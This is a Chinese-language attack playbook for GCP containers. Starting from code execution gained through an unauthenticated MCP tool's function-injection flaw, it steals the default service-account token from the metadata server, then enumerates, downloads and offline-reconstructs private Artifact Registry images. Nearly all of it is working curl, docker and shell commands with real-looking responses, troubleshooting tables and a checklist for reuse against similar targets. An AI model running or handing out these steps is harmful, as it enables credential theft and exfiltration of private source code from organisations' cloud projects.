# 容器内 GCP SA 元数据 token → 私有 Artifact Registry 全量读

来源链路：云端容器任意命令执行（本例：零鉴权 MCP 的 `SheluderTool.condition` 进 `new Function`
→ `spawnSync(process.execPath, ['-e', script])`）→ 容器内出站到 metadata server
→ 用 SA token 打 Artifact Registry。**全程零云账号、零 gcloud 凭据。**

## 0. 前置

- 已取得容器内代码执行/命令执行能力。
- 容器运行在 GCP（Cloud Run / GCE / GKE 均可），`169.254.169.254` 可从容器内访问。
- 目标镜像仓库所在 region 已知或可枚举（`<region>-docker.pkg.dev`）。
- 无需任何身份：要的是容器自带的默认计算服务账号
  （形如 `<项目号>-compute@developer.gserviceaccount.com`）。

## 1. 五步取证（顺序固定）

### S1 取 access token

```bash
curl -s -H 'Metadata-Flavor: Google' \
  'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token'
# 200 {"access_token":"ya29.c…","expires_in":448,"token_type":"Bearer"}

curl -s -H 'Metadata-Flavor: Google' \
  'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email'
# <项目号>-compute@developer.gserviceaccount.com
```

`Metadata-Flavor: Google` 是硬要求，缺这条头一律 403。token 生命周期约 **450s**，长任务要重取。

### S2 列举全部私有仓库（主判据）

```bash
TOKEN=$(curl -s -H 'Metadata-Flavor: Google' \
  'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
REG='https://<region>-docker.pkg.dev'

curl -s -H "Authorization: Bearer $TOKEN" "$REG/v2/_catalog?n=50"
```

```
200 application/json
{"repositories":["<project>/docker-images/<backend>",
                 "<project>/docker-images/<grapher>",
                 "<project>/cloud-run-source-deploy/<core>",
                 "<project>/docker-images/<ai-svc>",
                 "<project>/docker-images/<sim>"]}
```

> `/v2/_catalog` 返回 200 且带 `repositories` 数组，就等于「该 SA 拥有整个项目的仓库读权限」。
> 若 `_catalog` 403 但已知仓库名却 200，说明权限被收窄到 repo 级，此时靠 buildTx 报错、前端 bundle、
> Cloud Run 默认域名（`<svc>-<项目号>.<region>.run.app`）反推 repo 名即可。

### S3 取 manifest

```bash
curl -s -D - -H "Authorization: Bearer $TOKEN" \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  "$REG/v2/<project>/<repo>/manifests/latest" -o manifest.json
```

```
200
Docker-Content-Digest: sha256:4c7ee5d7…
Content-Type: application/vnd.docker.distribution.manifest.v2+json
→ layers: 31, 合计 totalBytes ≈ 689,352,742
```

### S4 取 config blob（「源码级」的性价比最高一步，十几 KB）

```bash
curl -s -H "Authorization: Bearer $TOKEN" -o config.json \
  "$REG/v2/<project>/<repo>/blobs/sha256:<config-digest>"
python3 -m json.tool config.json | head -60
```

实测解出：

```
config.Cmd      = ["node","dist/index.cjs"]
config.User     = "nodejs"
Env             = PORT=8081, PRISMA_QUERY_ENGINE_LIBRARY=…libquery_engine-linux-musl-openssl-3.0.x.so.node
history[].created_by = COPY /app/apps/api/dist ./dist
                       COPY /app/packages/{core,protocols,cache,common,abi,cloud-storage,database}/dist
```

→ 直接暴露：运行时、启动入口、端口、ORM、以及 monorepo 的包划分（后续解层时按这个目录结构去读代码）。
**本次实例的 ENV 内无凭据**，这是需要如实记录的阴性边界（不要默认「env 里一定有密钥」）。

### S5 layer blob 探活

```bash
curl -s -o /dev/null -D - -H "Authorization: Bearer $TOKEN" \
  -H 'Range: bytes=0-255' \
  "$REG/v2/<project>/<repo>/blobs/sha256:<layer-digest>"
```

```
206
content-range: bytes 0-92/93
```

206 = 层内容可取（本实例最小层仅 93 字节，Range 响应跨度被服务端裁剪属正常）。

### S6 全量拉取与离线还原

```bash
# 有 docker 的环境最省事
echo "$TOKEN" | docker login -u oauth2accesstoken --password-stdin "$REG"
docker pull "$REG/<project>/<repo>:latest"

# 无 docker：按 manifest.json 的 layers 逐个 GET blobs，再顺序解包
mkdir rootfs
for d in $(python3 -c 'import json;print("\n".join(l["digest"] for l in json.load(open("manifest.json"))["layers"]))'); do
  curl -s -H "Authorization: Bearer $TOKEN" "$REG/v2/<project>/<repo>/blobs/$d" -o layer.tgz
  tar -xzf layer.tgz -C rootfs 2>/dev/null
done
# 之后按 S4 拿到的目录结构读 rootfs/app/apps/api/dist/**、rootfs/app/packages/**/dist/**
```

## 2. 判据（四档，逐档加硬）

| 档 | 证据 | 结论 |
|----|------|------|
| 1 | `_catalog` 200 且有 `repositories` | 该 SA 具备项目级仓库枚举权限 |
| 2 | `manifests/latest` 200 + `Docker-Content-Digest` + `layers`/`totalBytes` | 镜像可完整定位 |
| 3 | config blob 200，能解出 `Cmd`/`Env`/`User`/`history` | 源码级结构与部署方式泄露 |
| 4 | layer blob 带 Range 得 206 | 层内容可全量下载，可离线还原代码 |

## 3. 同 token 的阴性边界（必须一起测，用来定权限范围）

同一枚 token 实测结果（本实例）：

```
compute  aggregated/instances      → 403 Required 'compute.instances.list' permission
logging  entries:list              → 403 Permission denied for all log views
cloudkms keyRings.list             → 403
pubsub   topics.list               → 403
iamcredentials generateAccessToken → 403 permission=iam.serviceAccounts.getAccessToken
monitoring metricDescriptors.list  → 403
firestore                          → 403 reason=SERVICE_DISABLED
bigquery datasets                  → 200 但 count=0
```

结论：这是「Artifact Registry 只读」一条独立可读云面 —— **没有** `iamcredentials` 冒充、
**没有**日志/计算/密钥面。不要把这条战果误写成「拿到项目管理员」，也别指望靠它横向提权。

## 4. 常见失败原因

| 现象 | 原因 |
|------|------|
| metadata 403 | 漏了 `Metadata-Flavor: Google`；或容器非 GCP / metadata 被屏蔽 |
| `_catalog` 401/403 | token 过期（≈450s）需重取；或 region 写错（不同 region 是不同端点）；或 SA 无该仓库读权限 |
| `_catalog` 200 但 repositories 为空 | 该 region 下确实没有仓库，换 region 再试 |
| manifests 返回 `manifest.list.v2` | 漏了 `Accept: application/vnd.docker.distribution.manifest.v2+json`，拿到的层数与目标架构不符 |
| 404 `NAME_UNKNOWN` | 仓库名拼错；`<project>` 段是 GCP 项目 ID 而非项目号时更常见 |
| 分页只拿到 N 个 | `_catalog` 是分页接口，需按响应 `Link` 头带 `last=` 续页 |
| blob 返回 307 到 `storage.googleapis.com` | 用 `curl -L` 跟随跳转（本实例实测是直返 200/206，未出现跳转） |
| 拿宿主机 `gcloud auth print-access-token` 代替 | 无效：audience/scope 不同，必须是容器内 metadata 签发的那枚 |

## 5. 同类目标速用清单

1. 先确认容器在云上（`169.254.169.254` 可达 + 能取到 SA email）。
2. 猜 region：从镜像引用、Cloud Run 默认域名、前端 bundle 里的 `run.app` 基址反推。
3. 一律先打 `_catalog`（一击定性），再按 `repositories` 里的名字逐个取 manifests。
4. **优先看 config blob**：十几 KB 换到启动命令 + 端口 + 依赖 + monorepo 目录树，产出比最高。
5. 层内容按需再拉；全量拉一个 Node 后端通常 0.2–0.8GB，注意磁盘。
6. 一定要跑第 3 节的阴性边界，把「权限到哪」写清楚，避免高估战果。